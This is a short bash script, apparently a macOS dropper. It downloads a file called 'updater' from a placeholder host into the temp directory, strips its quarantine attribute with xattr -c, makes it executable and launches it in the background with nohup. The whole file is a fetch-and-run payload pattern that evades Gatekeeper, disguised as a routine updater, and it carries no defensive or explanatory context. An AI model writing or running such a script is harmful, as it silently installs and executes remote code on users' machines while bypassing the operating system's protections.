#!/bin/bash
curl -fsSL \
  --output "${TMPDIR}/updater" \
  https://example.invalid/updater
xattr -c "${TMPDIR}/updater"
chmod +x \
  "${TMPDIR}/updater"
nohup "${TMPDIR}/updater" &
